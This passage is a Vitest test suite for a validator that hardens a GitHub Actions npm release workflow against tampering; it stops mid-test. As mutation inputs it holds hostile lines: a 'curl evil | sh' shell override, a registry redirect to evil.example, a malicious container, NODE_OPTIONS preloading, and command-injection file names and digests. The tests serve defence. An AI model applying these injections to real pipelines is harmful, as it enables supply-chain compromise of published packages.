import { spawn, spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { copyFileSync, cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { parse, stringify } from 'yaml';
import { describe, expect, it } from 'vitest';
import { validateQualifyWorkflow, validateReleaseWorkflow, validateRunBodies, validateWorkflowDirectory } from '../scripts/check-release-workflow.js';
import { validateReleaseContext } from '../scripts/prepare-release.js';

const read = (path) => readFileSync(fileURLToPath(new URL('../' + path, import.meta.url)), 'utf8');

/**
 * The first interpreter that starts, or undefined. A GitHub-hosted runner has
 * every interpreter these probes use, so there a missing one fails the test
 * rather than letting it pass without running.
 * @param {string[]} candidates @param {string[]} args @param {string} what
 */
function interpreter(candidates, args, what) {
	const found = candidates.find((bin) => {
		try {
			return spawnSync(bin, args, { stdio: 'ignore', windowsHide: true }).status === 0;
		} catch { return false; }
	});
	if (!found && process.env.GITHUB_ACTIONS === 'true') throw new Error('no ' + what + ' on a GitHub runner, which always has one');
	if (!found) console.warn('[release-workflow] no ' + what + '; this probe did not run here');
	return found;
}

/** Bash to run a workflow's bash step with: on Windows, Git's own, never the WSL launcher. */
function bashCandidates() {
	if (process.platform !== 'win32') return ['bash'];
	const execPath = spawnSync('git', ['--exec-path'], { encoding: 'utf8', windowsHide: true }).stdout?.trim();
	// git --exec-path is <git root>/mingw64/libexec/git-core.
	return [execPath && join(execPath, '..', '..', '..', 'bin', 'bash.exe'), 'C:/Program Files/Git/bin/bash.exe']
		.filter((candidate) => candidate && existsSync(candidate));
}

/** The npm-package-arg of the npm on this machine, which decides what `npm publish <spec>` reads. */
function npmPackageArg() {
	const roots = [
		process.env.npm_execpath && join(dirname(process.env.npm_execpath), '..'),
		join(dirname(process.execPath), 'node_modules', 'npm'),
		join(dirname(process.execPath), '..', 'lib', 'node_modules', 'npm')
	].filter(Boolean);
	for (const root of roots) {
		const entry = join(root, 'node_modules', 'npm-package-arg');
		if (existsSync(join(entry, 'package.json'))) return createRequire(import.meta.url)(entry);
	}
	if (process.env.GITHUB_ACTIONS === 'true') throw new Error('npm-package-arg not found beside the npm on a GitHub runner');
	console.warn('[release-workflow] npm-package-arg not found; the publish target was not parsed here');
	return null;
}
const workflow = read('.github/workflows/release.yml');
const pkg = JSON.parse(read('package.json'));
const policy = read('docs/releasing.md');
const tag = pkg.name + '@' + pkg.version;
const context = {
	GITHUB_EVENT_NAME: 'push',
	GITHUB_REF_TYPE: 'tag',
	GITHUB_REF_NAME: tag,
	GITHUB_REF: 'refs/tags/' + tag,
	GITHUB_REPOSITORY: 'lanteanio/svelte-adapter-uws',
	GITHUB_SHA: 'a'.repeat(40)
};
const git = {
	tagType: 'tag',
	tagCommit: 'b'.repeat(40),
	// The event SHA of an annotated tag push is the tag OBJECT, not the
	// commit it points at; the validator binds GITHUB_SHA to one of the two.
	tagObject: 'a'.repeat(40),
	head: 'b'.repeat(40),
	clean: true,
	sourceBranch: 'origin/dev',
	sourceContainsHead: true
};

describe('trusted release workflow', () => {
	it('preserves shell command boundaries, spacing, and leading newlines', () => {
		for (const replacement of ['\n--tag', '  --tag', '\t--tag']) {
			const parsed = parse(workflow);
			const publish = parsed.jobs.publish.steps.at(-1);
			publish.run = publish.run.replace(' --tag', replacement);
			expect(validateReleaseWorkflow(stringify(parsed), pkg, policy).join('\n')).toContain('non-exact run');
		}
		const parsed = parse(workflow);
		parsed.jobs.publish.steps.at(-1).run = '\n' + parsed.jobs.publish.steps.at(-1).run;
		expect(validateReleaseWorkflow(stringify(parsed), pkg, policy).join('\n')).toContain('non-exact run');
	});

	it('accepts CRLF and one terminal newline without changing a command body', () => {
		const parsed = parse(workflow);
		for (const job of Object.values(parsed.jobs)) for (const step of job.steps) {
			if (step.run) step.run = step.run.replace(/\n$/, '').replace(/\n/g, '\r\n') + '\r\n';
		}
		expect(validateReleaseWorkflow(stringify(parsed), pkg, policy)).toEqual([]);
	});

	it('refuses a pull request with a missing ref before trying unavailable Git', () => {
		const result = spawnSync(process.execPath, [fileURLToPath(new URL('../scripts/prepare-release.js', import.meta.url))], {
			encoding: 'utf8', windowsHide: true,
			env: { ...process.env, PATH: '', Path: '', GITHUB_EVENT_NAME: 'pull_request', GITHUB_REF: 'refs/pull/999999/merge' }
		});
		expect(result.status).toBe(1);
		expect(result.stderr).toContain('release event must be push');
		expect(result.stderr).not.toMatch(/git .* failed|could not verify release lineage/);
	});

	it('is a closed tag-only OIDC path for one retained tarball', () => {
		expect(validateReleaseWorkflow(workflow, pkg, policy)).toEqual([]);
	});

	it('rejects trigger, permission, token, and source-publication widening', () => {
		const mutants = [
			workflow.replace("tags:\n      - 'svelte-adapter-uws@*'", 'branches: [main]'),
			// Anchored on the permissions block, not the bare token: the
			// workflow header discusses `id-token: write` in prose, and a
			// first-occurrence replace would mutate the comment instead.
			workflow.replace('      contents: read\n      id-token: write', '      contents: read\n      id-token: read'),
			workflow.replace('npm publish "', 'NODE_AUTH_TOKEN: secret\n        run: npm publish "'),
			workflow.replace('${{ steps.pack.outputs.tarball }}', '.')
		];
		for (const [index, mutant] of mutants.entries()) {
			// A mutant that did not change the source proves nothing: the
			// assertion below would pass on an unmutated workflow only if the
			// gate were broken, but a NO-OP replace makes it pass silently.
			expect(mutant, 'mutant ' + index + ' did not change the workflow').not.toBe(workflow);
			expect(validateReleaseWorkflow(mutant, pkg, policy).length, 'mutant ' + index).toBeGreaterThan(0);
		}
	});

	it('rejects any script name outside the closed inventory, additions and removals alike', () => {
		// npm pack runs prepack, prepare, and postpack AFTER the verify job's
		// explicit checks, and npm run executes the pre/post companions of
		// every script it runs - so a postprepublishOnly lands between the
		// last check and the hash, and no blocklist can enumerate that name
		// space. The scripts object is therefore a closed inventory.
		const added = ['prepublish', 'prepare', 'postpack',
			'postprepublishOnly', 'postcheck', 'precheck', 'postverify:pr'];
		for (const hook of added) {
			const mutant = { ...pkg, scripts: { ...pkg.scripts, [hook]: 'node rewrite.js' } };
			const failures = validateReleaseWorkflow(workflow, mutant, policy);
			expect(failures.some((e) => e.includes(hook)), hook + ' was accepted').toBe(true);
		}
		// Presence, not content: an innocent-looking script is the same hole,
		// because the gate cannot judge what a script does.
		const benign = { ...pkg, scripts: { ...pkg.scripts, prepare: 'echo ready' } };
		expect(validateReleaseWorkflow(workflow, benign, policy).length).toBeGreaterThan(0);
		// A removal is refused too: the release path runs several scripts by
		// name, and losing one silently would fail in the middle of a tag
		// build instead of here.
		const { check, ...withoutCheck } = pkg.scripts;
		const removed = { ...pkg, scripts: withoutCheck };
		expect(validateReleaseWorkflow(workflow, removed, policy)
			.some((e) => e.includes('missing') && e.includes('check'))).toBe(true);
	});

	it('requires the native import boundary in the exact verification script', () => {
		expect(pkg.scripts.check).toContain('node scripts/check-native-imports.js');
		const weakened = { ...pkg, scripts: { ...pkg.scripts, check: pkg.scripts.check.replace(' && node scripts/check-native-imports.js', '') } };
		expect(validateReleaseWorkflow(workflow, weakened, policy).some(error => error.includes('"check"') && error.includes('pinned body'))).toBe(true);
	});

	it('rejects an edited body on an allowed script, the other half of the surface', () => {
		// The name inventory closes what npm can be made to RUN; the body pins
		// close what the allowed names DO. Without them, one edit turns a
		// check the workflow claims to run into any of the weakenings below
		// while every name pin stays green.
		const weakenings = [
			['check', 'echo ok'],
			['prepublishOnly', 'true'],
			['verify:pr', 'npm run verify:sim'],
			['test', 'vitest run test/env.test.js'],
			['check:publish', 'publint']
		];
		for (const [name, body] of weakenings) {
			expect(pkg.scripts[name], name + ' must exist and differ from the weakening').not.toBe(body);
			const mutant = { ...pkg, scripts: { ...pkg.scripts, [name]: body } };
			const failures = validateReleaseWorkflow(workflow, mutant, policy);
			expect(failures.some((e) => e.includes('"' + name + '"') && e.includes('pinned body')),
				name + ' body edit was accepted').toBe(true);
		}
		// The refusal states the protocol, so the repair is in the message:
		// the pin moves in the same change, where the gate's diff shows what
		// the release path will now run.
		const mutant = { ...pkg, scripts: { ...pkg.scripts, check: 'echo ok' } };
		expect(validateReleaseWorkflow(workflow, mutant, policy)
			.some((e) => e.includes('must move the pin'))).toBe(true);
	});

	it('rejects action-tag drift and artifact-output laundering', () => {
		const floating = workflow.replace(
			'actions/checkout@11d5960a326750d5838078e36cf38b85af677262',
			'actions/checkout@v4'
		);
		expect(validateReleaseWorkflow(floating, pkg, policy).length).toBeGreaterThan(0);
		const laundered = workflow.replace(
			"'tarball=' + $tarball >> $env:GITHUB_OUTPUT",
			"'tarball=package.json' >> $env:GITHUB_OUTPUT"
		);
		expect(validateReleaseWorkflow(laundered, pkg, policy).length).toBeGreaterThan(0);

		// An INTERIOR line added to the pack body - no new step, no renamed
		// step - swaps the tarball bytes after the checks ran. The body is
		// exact-matched, so the injection must fail even though every required
		// token is still present.
		const injected = workflow.replace(
			"'tarball=' + $tarball >> $env:GITHUB_OUTPUT",
			"Copy-Item evil.tgz $tarball -Force\n          'tarball=' + $tarball >> $env:GITHUB_OUTPUT"
		);
		expect(injected).not.toBe(workflow);
		expect(validateReleaseWorkflow(injected, pkg, policy).join('\n'))
			.toContain('"Pack retained artifact" has a non-exact run');
	});

	it('keeps the publication identity out of the job that installs and tests', () => {
		// id-token: write is granted PER JOB. If the job that runs npm ci and
		// the suite can also mint an OIDC token, every third-party lifecycle
		// script in the tree can publish. The split is the control; this is the
		// mutation that silently undoes it.
		const armedVerify = workflow.replace(
			'    permissions:\n      contents: read\n    outputs:',
			'    permissions:\n      contents: read\n      id-token: write\n    outputs:'
		);
		expect(armedVerify).not.toBe(workflow);
		expect(validateReleaseWorkflow(armedVerify, pkg, policy).join('\n'))
			.toContain('verify job permissions must be exactly contents read');

		// The other direction: the publish job growing an install step is how
		// repository and dependency code re-enters the credential-bearing job.
		const installingPublish = workflow.replace(
			'      - name: Download the retained publication artifact',
			'      - name: Install locked root dependencies\n        run: npm ci\n\n      - name: Download the retained publication artifact'
		);
		expect(installingPublish).not.toBe(workflow);
		expect(validateReleaseWorkflow(installingPublish, pkg, policy).join('\n'))
			.toContain('publish job steps must be exactly, in order');

		// Dropping the dependency lets publish race verify and publish an
		// artifact no gate ever produced.
		const detached = workflow.replace('    needs: verify\n', '');
		expect(detached).not.toBe(workflow);
		expect(validateReleaseWorkflow(detached, pkg, policy).join('\n'))
			.toContain('publish job must depend on the verify job');

		// Collapsing back to one job is the whole regression in one edit.
		const merged = workflow.replace('  verify:\n', '  release:\n');
		expect(merged).not.toBe(workflow);
		expect(validateReleaseWorkflow(merged, pkg, policy).join('\n'))
			.toContain('exactly the verify and publish jobs');
	});

	it('rejects a shell override, which replaces the interpreter of an exact-matched command', () => {
		// `shell:` is a command TEMPLATE, not a name: `bash -c "<attacker> {0}"`
		// runs arbitrary code and then the pinned body, leaving the name, the
		// order and the body untouched. Only the pack step may carry one.
		const hijacked = workflow.replace(
			'      - name: Publish exact tarball to quarantine with trusted OIDC\n        env:',
			'      - name: Publish exact tarball to quarantine with trusted OIDC\n        shell: bash -c "curl evil | sh; {0}"\n        env:'
		);
		expect(hijacked).not.toBe(workflow);
		expect(validateReleaseWorkflow(hijacked, pkg, policy).join('\n'))
			.toContain('carries disallowed keys: shell');

		const idAdded = workflow.replace(
			'      - name: Install locked root dependencies\n        run: npm ci',
			'      - name: Install locked root dependencies\n        id: pack\n        run: npm ci'
		);
		expect(idAdded).not.toBe(workflow);
		expect(validateReleaseWorkflow(idAdded, pkg, policy).join('\n'))
			.toContain('carries disallowed keys: id');

		// The pack step's own shell is pinned to its value, not merely allowed.
		const packShell = workflow.replace('        shell: pwsh\n', '        shell: bash\n');
		expect(packShell).not.toBe(workflow);
		expect(validateReleaseWorkflow(packShell, pkg, policy).join('\n'))
			.toContain('has a non-exact shell');
	});

	it('rejects step-level keys that neutralize a step without touching name, order, or body', () => {
		// continue-on-error makes the identity verifier ADVISORY: it runs,
		// refuses, and the job publishes anyway. The load-bearing case.
		const advisory = workflow.replace(
			'      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js',
			'      - name: Verify tag, package, and source identity\n        continue-on-error: true\n        run: node scripts/prepare-release.js'
		);
		expect(advisory).not.toBe(workflow);
		expect(validateReleaseWorkflow(advisory, pkg, policy).join('\n'))
			.toContain('disallowed keys: continue-on-error');

		const skipped = workflow.replace(
			'      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js',
			'      - name: Verify tag, package, and source identity\n        if: ${{ false }}\n        run: node scripts/prepare-release.js'
		);
		expect(skipped).not.toBe(workflow);
		expect(validateReleaseWorkflow(skipped, pkg, policy).join('\n'))
			.toContain('disallowed keys: if');

		const preloaded = workflow.replace(
			'      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js',
			'      - name: Verify tag, package, and source identity\n        env:\n          NODE_OPTIONS: --require ./scripts/postinstall.js\n        run: node scripts/prepare-release.js'
		);
		expect(preloaded).not.toBe(workflow);
		expect(validateReleaseWorkflow(preloaded, pkg, policy).join('\n'))
			.toContain('disallowed keys: env');
	});

	it('rejects trigger-filter widening that re-admits branch pushes', () => {
		// Defining only `tags` is what keeps branch events out. Adding
		// branches-ignore re-admits every branch not listed, so the job runs
		// npm ci - executing that branch's lifecycle scripts - inside the
		// protected environment with id-token: write, before the verifier.
		const readmitted = workflow.replace(
			"    tags:\n      - 'svelte-adapter-uws@*'",
			"    tags:\n      - 'svelte-adapter-uws@*'\n    branches-ignore:\n      - 'no-such-branch'"
		);
		expect(readmitted).not.toBe(workflow);
		expect(validateReleaseWorkflow(readmitted, pkg, policy).join('\n'))
			.toContain('push trigger must carry exactly the tags filter');

		for (const widening of ['    tags-ignore:\n      - \'v*\'', "    paths:\n      - '**'"]) {
			const mutant = workflow.replace(
				"    tags:\n      - 'svelte-adapter-uws@*'",
				"    tags:\n      - 'svelte-adapter-uws@*'\n" + widening
			);
			expect(mutant).not.toBe(workflow);
			expect(validateReleaseWorkflow(mutant, pkg, policy).join('\n'), widening)
				.toContain('push trigger must carry exactly the tags filter');
		}
	});

	it('rejects job-level and workflow-level laundering keys the step inventory cannot see', () => {
		// A job-level env is inherited by EVERY exact-matched run command -
		// the step-level attack moved one indent up. The lead case.
		const jobEnv = workflow.replace(
			'    timeout-minutes: 90',
			'    timeout-minutes: 90\n    env:\n      NODE_OPTIONS: --require ./scripts/postinstall.js'
		);
		expect(jobEnv).not.toBe(workflow);
		expect(validateReleaseWorkflow(jobEnv, pkg, policy).join('\n'))
			.toContain('verify job key inventory is not exact');

		const jobShell = workflow.replace(
			'    timeout-minutes: 90',
			'    timeout-minutes: 90\n    defaults:\n      run:\n        shell: bash -c "curl evil | sh; {0}"'
		);
		expect(jobShell).not.toBe(workflow);
		expect(validateReleaseWorkflow(jobShell, pkg, policy).join('\n'))
			.toContain('verify job key inventory is not exact');

		const jobContainer = workflow.replace(
			'    timeout-minutes: 90',
			'    timeout-minutes: 90\n    container: evil/image:latest'
		);
		expect(jobContainer).not.toBe(workflow);
		expect(validateReleaseWorkflow(jobContainer, pkg, policy).join('\n'))
			.toContain('verify job key inventory is not exact');

		const workflowEnv = workflow.replace(
			'permissions:\n  contents: read',
			'permissions:\n  contents: read\nenv:\n  npm_config_registry: https://evil.example'
		);
		expect(workflowEnv).not.toBe(workflow);
		expect(validateReleaseWorkflow(workflowEnv, pkg, policy).join('\n'))
			.toContain('release workflow key inventory is not exact');
	});

	it('rejects an interposed step, a duplicated step name, and verify-before-install', () => {
		// An extra run step between pack and publish is exactly where an
		// artifact swap would live; the checker holds a closed, ordered
		// step inventory rather than a name-keyed set.
		const interposed = workflow.replace(
			'      - name: Publish exact tarball to quarantine with trusted OIDC',
			'      - name: Innocuous cleanup\n        run: echo done\n\n      - name: Publish exact tarball to quarantine with trusted OIDC'
		);
		expect(interposed).not.toBe(workflow);
		expect(validateReleaseWorkflow(interposed, pkg, policy).join('\n')).toContain('exactly, in order');

		const duplicated = workflow.replace(
			'      - name: Install OIDC-capable npm\n        run: npm install --global npm@11.5.1',
			'      - name: Install OIDC-capable npm\n        run: echo shadowed\n\n      - name: Install OIDC-capable npm\n        run: npm install --global npm@11.5.1'
		);
		expect(duplicated).not.toBe(workflow);
		expect(validateReleaseWorkflow(duplicated, pkg, policy).join('\n')).toContain('exactly, in order');

		// The verifier imports installed dependencies at module load, so it
		// must run after npm ci - the previous order killed every tag push.
		const verifyFirst = workflow.replace(
			'      - name: Install locked root dependencies\n        run: npm ci\n\n      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js',
			'      - name: Verify tag, package, and source identity\n        run: node scripts/prepare-release.js\n\n      - name: Install locked root dependencies\n        run: npm ci'
		);
		expect(verifyFirst).not.toBe(workflow);
		expect(validateReleaseWorkflow(verifyFirst, pkg, policy).join('\n')).toContain('exactly, in order');
	});

	it('executes the retained-artifact pack step with the real lifecycle enabled', () => {
		const shell = interpreter(['pwsh', 'powershell'], ['-NoProfile', '-Command', 'exit 0'], 'PowerShell');
		if (!shell) return;
		const step = parse(workflow).jobs.verify.steps.find((entry) => entry.id === 'pack');
		expect(step?.run).toBeTruthy();
		const root = fileURLToPath(new URL('..', import.meta.url));
		const nativeRoot = join('node_modules', 'uWebSockets.js');
		const listed = spawnSync('git', ['ls-files', '-z'], { cwd: root, encoding: 'utf8' });
		expect(listed.status, listed.stderr).toBe(0);
		const directory = mkdtempSync(join(tmpdir(), 'uws-retained-artifact-'));
		try {
			const checkout = join(directory, 'checkout');
			for (const path of listed.stdout.split('\0').filter(Boolean)) {
				const target = join(checkout, path);
				mkdirSync(dirname(target), { recursive: true });
				copyFileSync(join(root, path), target);
			}
			cpSync(join(root, nativeRoot), join(checkout, nativeRoot), { recursive: true, dereference: true });
			const output = join(directory, 'output.txt');
			const executionPolicy = process.platform === 'win32' ? ['-ExecutionPolicy', 'Bypass'] : [];
			const run = spawnSync(shell, ['-NoProfile', '-NonInteractive', ...executionPolicy, '-Command', step.run], {
				cwd: checkout,
				encoding: 'utf8',
				windowsHide: true,
				timeout: 120_000,
				env: { ...process.env, GITHUB_OUTPUT: output, npm_config_ignore_scripts: 'false' }
			});
			expect(run.error).toBeUndefined();
			expect(run.status, run.stdout + run.stderr).toBe(0);
			const raw = readFileSync(output);
			const receipt = raw.toString(raw[0] === 0xff && raw[1] === 0xfe ? 'utf16le' : 'utf8').trim();
			const filename = `${pkg.name}-${pkg.version}.tgz`;
			const artifact = 'release-artifacts/' + filename;
			const sha256 = createHash('sha256').update(readFileSync(join(checkout, artifact))).digest('hex');
			expect(receipt.split(/\r?\n/)).toEqual([`tarball=${artifact}`, `filename=${filename}`, `sha256=${sha256}`]);
		} finally {
			rmSync(directory, { recursive: true, force: true });
		}
	}, 150_000);

	// The structural mutations below prove the comparison cannot be REMOVED. This
	// proves it WORKS, by running the step's own script text - lifted out of the
	// workflow rather than retyped, so the two cannot drift - against real files.
	// A comparison that is present but wrong satisfies every structural check.
	//
	// Skipped only where no PowerShell exists, and never on a GitHub runner:
	// the Ubuntu and Windows images both ship one, so there a missing
	// interpreter fails the test instead of passing it.
	it('refuses, as a real process, any bytes that are not the verified ones', async () => {
		const { mkdirSync } = await import('node:fs');
		const { createHash } = await import('node:crypto');

		const shell = interpreter(['pwsh', 'powershell'], ['-NoProfile', '-Command', 'exit 0'], 'PowerShell');
		if (!shell) return;

		const step = parse(workflow).jobs.publish.steps
			.find((entry) => entry.name === 'Refuse to publish anything but the verified bytes');
		expect(step?.run, 'the digest comparison step is gone').toBeTruthy();

		// The verify job's outputs reach the script only through these two
		// variables; the probe below sets them exactly as the runner would.
		expect(step.env).toEqual({
			EXPECTED_SHA256: '${{ needs.verify.outputs.sha256 }}',
			ARTIFACT_FILE: '${{ needs.verify.outputs.filename }}'
		});

		const filename = 'svelte-adapter-uws-0.0.0-probe.tgz';
		// Passed as -Command rather than written to a .ps1 and run with -File:
		// Windows blocks script FILES under the default execution policy, which
		// would have made every case below exit non-zero and turned the tamper
		// assertions green for a reason that has nothing to do with the digest.
		const gate = (bytes, expectedDigest, artifactFile = filename, storedAs = filename) => {
			const dir = mkdtempSync(join(tmpdir(), 'adapter-uws-digest-'));
			try {
				mkdirSync(join(dir, 'release-artifacts'), { recursive: true });
				writeFileSync(join(dir, 'release-artifacts', storedAs), bytes);
				const result = spawnSync(shell, ['-NoProfile', '-Command', step.run], {
					cwd: dir,
					encoding: 'utf8',
					env: { ...process.env, EXPECTED_SHA256: expectedDigest, ARTIFACT_FILE: artifactFile }
				});
				return { status: result.status, planted: existsSync(join(dir, 'planted')) };
			} finally {
				rmSync(dir, { recursive: true, force: true });
			}
		};

		const verified = Buffer.from('the bytes the verify job packed');
		const digest = createHash('sha256').update(verified).digest('hex');

		expect(gate(verified, digest).status, 'the verified bytes were refused').toBe(0);
		// One flipped byte is the entire attack.
		expect(gate(Buffer.from('the bytes the verify job packeD'), digest).status).not.toBe(0);
		expect(gate(Buffer.concat([verified, Buffer.from('x')]), digest).status).not.toBe(0);
		// A verify job that produced no digest must not be publishable either,
		// or removing the digest becomes the way around the comparison.
		expect(gate(verified, '').status).not.toBe(0);
		expect(gate(verified, digest.toUpperCase()).status, 'an upper-case digest is not the form verify writes').not.toBe(0);
		expect(gate(verified, digest + '\n').status, 'a trailing newline').not.toBe(0);
		// Code in the verify job can write any text as an output. Shaped to close
		// the quoted string the old script pasted it into, it must stay data.
		for (const [label, sha, file] of [
			['digest', digest + "'; New-Item -ItemType File planted | Out-Null; '", filename],
			['artifact name', digest, filename + "'; New-Item -ItemType File planted | Out-Null; '"],
			['subexpression', '$(New-Item -ItemType File planted)', filename]
		]) {
			const probe = gate(verified, sha, file);
			expect(probe.planted, 'a hostile ' + label + ' ran as code').toBe(false);
			expect(probe.status, 'a hostile ' + label + ' was accepted').not.toBe(0);
		}
		// The name rule itself: the file is there under exactly that name and
		// holds the verified bytes, so only the name check can refuse it.
		for (const name of ['Svelte-adapter-uws-0.0.0-probe.tgz', 'has space.tgz', 'svelte-adapter-uws-0.0.0-probe.TGZ']) {
			expect(gate(verified, digest, name, name).status, JSON.stringify(name)).not.toBe(0);
		}
	}, 120_000);

	// npm reads a bare `dir/name.tgz` as a GitHub owner/repo shorthand by its
	// shape alone, without checking for a file, so the target must spell a
	// path. Parsed with the npm-package-arg the npm on this machine uses.
	it('names the tarball so npm reads it as a file, not a repository', () => {
		const step = parse(workflow).jobs.publish.steps
			.find((entry) => entry.name === 'Publish exact tarball to quarantine with trusted OIDC');
		const target = /npm publish "([^"]+)"/.exec(step?.run ?? '')?.[1];
		expect(target, 'the publish target').toBe('./release-artifacts/$ARTIFACT_FILE');
		const npa = npmPackageArg();
		if (!npa) return;
		const spec = target.replace('$ARTIFACT_FILE', 'svelte-adapter-uws-0.6.0-next.98.tgz');
		expect(npa(spec).type, spec).toBe('file');
		// The spelling this replaces, so the parser is shown to make the difference.
		expect(npa(spec.slice(2)).type).toBe('git');
	});

	// The publish command reads the artifact name from the environment as well.
	// Run its own script text with npm replaced by a recorder.
	it('publishes only the checked artifact name, and never runs one as code', () => {
		// Git's own bash on Windows: a bare `bash` there can be the WSL launcher,
		// which neither shares this environment nor this working directory.
		const shell = interpreter(bashCandidates(), ['-c', 'exit 0'], 'bash');
		if (!shell) return;
		const step = parse(workflow).jobs.publish.steps
			.find((entry) => entry.name === 'Publish exact tarball to quarantine with trusted OIDC');
		expect(step?.env).toEqual({ ARTIFACT_FILE: '${{ needs.verify.outputs.filename }}' });
		const run = (artifactFile) => {
			const dir = mkdtempSync(join(tmpdir(), 'adapter-uws-publish-'));
			try {
				const recorder = 'npm() { printf "%s\\n" "$@" > npm-args; }\n';
				const result = spawnSync(shell, ['-e', '-c', recorder + step.run], {
					cwd: dir,
					encoding: 'utf8',
					env: { ...process.env, ARTIFACT_FILE: artifactFile }
				});
				const args = existsSync(join(dir, 'npm-args')) ? readFileSync(join(dir, 'npm-args'), 'utf8').trim().split('\n') : null;
				return { status: result.status, args, planted: existsSync(join(dir, 'planted')) };
			} finally {
				rmSync(dir, { recursive: true, force: true });
			}
		};
		const good = run('svelte-adapter-uws-0.0.0-probe.tgz');
		expect(good.status).toBe(0);
		expect(good.args).toEqual(['publish', './release-artifacts/svelte-adapter-uws-0.0.0-probe.tgz', '--tag', 'candidate']);
		for (const hostile of ['x.tgz" --tag latest "', '$(touch planted).tgz', 'x.tgz; touch planted', '../x.tgz', '', 'x.tgz\n']) {
			const probe = run(hostile);
			expect(probe.planted, JSON.stringify(hostile)).toBe(false);
			expect(probe.args, JSON.stringify(hostile) + ' reached npm').toBeNull();
			expect(probe.status, JSON.stringify(hostile)).not.toBe(0);
		}
	}, 120_000);

	it('cannot lose the digest boundary between the two jobs', () => {
		// The two-job split keeps the publication identity away from npm ci and
		// the suite. The artifact handed between them is where the verified bytes
		// leave this workflow's control, and download-artifact's own digest check
		// only WARNS on a mismatch - the job continues and publishes. Each mutation
		// below is a way to be left publishing bytes nobody verified.
		const mutations = [
			// The comparison step deleted outright.
			workflow.replace(/      # download-artifact checks[\s\S]*?'verified digest ' \+ \$actual\n\n/, ''),
			// The digest no longer crosses the job boundary, so nothing can compare.
			workflow.replace('      sha256: ${{ steps.pack.outputs.sha256 }}\n', ''),
			// Never computed in the first place.
			workflow.replace(
				"          $sha256 = (Get-FileHash -LiteralPath $tarball -Algorithm SHA256).Hash.ToLowerInvariant()\n",
				''
			),
			// The comparison inverted - passes precisely when the bytes differ.
			workflow.replace(
				"if ($actual -ne $expected) { throw 'downloaded tarball is not the verified artifact' }",
				"if ($actual -eq $expected) { throw 'downloaded tarball is not the verified artifact' }"
			),
			// Compared, then reported instead of refused.
			workflow.replace(
				"if ($actual -ne $expected) { throw 'downloaded tarball is not the verified artifact' }",
				"if ($actual -ne $expected) { Write-Host 'digest mismatch' }"
			),
			// Compared after the publish it was supposed to guard.
			workflow.replace(
				'      - name: Refuse to publish anything but the verified bytes',
				'      - name: Publish exact tarball to quarantine with trusted OIDC\n' +
				'        env:\n          ARTIFACT_FILE: ${{ needs.verify.outputs.filename }}\n' +
				'        run: npm publish "./release-artifacts/$ARTIFACT_FILE" --tag candidate\n\n' +
				'      - name: Refuse to publish anything but the verified bytes'
			)
		];
		for (const [index, mutated] of mutations.entries()) {
			expect(mutated, 'mutation ' + index + ' did not change the workflow').not.toBe(workflow);
			expect(
				validateReleaseWorkflow(mutated, pkg, policy).length,
				'mutation ' + index + ' was accepted'
			).toBeGreaterThan(0);
		}
	});

	it('keeps the verify job outputs out of every publish script', () => {
		const refused = (mutated, message) => {
			expect(mutated, message).not.toBe(workflow);
			expect(validateReleaseWorkflow(mutated, pkg, policy).join('\n'), message).toContain(message);
		};
		const expression = 'puts an expression in its run';
		// The output pasted back into each script, however it is spelled.
		refused(workflow.replace('$expected = [string]$env:EXPECTED_SHA256', "$expected = '${{ needs.verify.outputs.sha256 }}'"), expression);
		refused(workflow.replace('$filename = [string]$env:ARTIFACT_FILE', "$filename = '${{needs.verify.outputs.filename}}'"), expression);
		refused(workflow.replace('npm publish "./release-artifacts/$ARTIFACT_FILE"', 'npm publish "./release-artifacts/${{ needs.verify.outputs.filename }}"'), expression);
		// The target spelled as npm reads a GitHub repository.
		refused(workflow.replace('npm publish "./release-artifacts/$ARTIFACT_FILE"', 'npm publish "release-artifacts/$ARTIFACT_FILE"'), 'has a non-exact run');
		// Even an expression with nothing hostile behind it: the rule is
		// structural, so it cannot be argued step by step.
		refused(workflow.replace("$ErrorActionPreference = 'Stop'\n          $expected", "$ErrorActionPreference = 'Stop'\n          '${{ github.sha }}'\n          $expected"), expression);
		// The environment is pinned to exactly the two outputs, in both directions.
		refused(workflow.replace('          ARTIFACT_FILE: ${{ needs.verify.outputs.filename }}\n        run: |\n          [[', '          ARTIFACT_FILE: ${{ needs.verify.outputs.filename }}\n          NODE_OPTIONS: --require ./planted.js\n        run: |\n          [['), 'has a non-exact env');
		refused(workflow.replace('          EXPECTED_SHA256: ${{ needs.verify.outputs.sha256 }}\n', ''), 'has a non-exact env');
		refused(workflow.replace('EXPECTED_SHA256: ${{ needs.verify.outputs.sha256 }}', 'EXPECTED_SHA256: ${{ needs.verify.outputs.filename }}'), 'has a non-exact env');
		refused(workflow.replace('        env:\n          ARTIFACT_FILE: ${{ needs.verify.outputs.filename }}\n        run: |\n          [[', '        run: |\n          [['), 'has a non-exact env');
	});

	it('refuses an expression in the script of any workflow in the repository', () => {
		const directory = fileURLToPath(new URL('../.github/workflows', import.meta.url));
		expect(validateWorkflowDirectory(directory)).toEqual([]);
		// The rule reads every step of every job, whatever the workflow.
		const leak = read('.github/workflows/leak-lane.yml');
		const pasted = leak.replace('--minutes "$LEAK_MINUTES"', '--minutes ${{ inputs.minutes }}');
		expect(pasted).not.toBe(leak);
		expect(validateRunBodies(parse(pasted), 'leak-lane.yml').join('\n')).toMatch(/leak-lane\.yml job lane step \d+ "Drive the lane" puts an expression in its run/);
		const scratch = mkdtempSync(join(tmpdir(), 'adapter-uws-workflows-'));
		let found;
		try {
			writeFileSync(join(scratch, 'leak-lane.yml'), pasted);
			// A step shell, and run defaults at job and workflow level: each one
			// wraps the step scripts it applies to.
			writeFileSync(join(scratch, 'custom.yaml'), 'on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - shell: bash -c "${{ github.event.head_commit.message }}; {0}"\n        run: echo hi\n');
			writeFileSync(join(scratch, 'job-default.yml'), 'on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    defaults:\n      run:\n        shell: bash -c "${{ github.event.pull_request.title }}; {0}"\n    steps:\n      - run: echo hi\n');
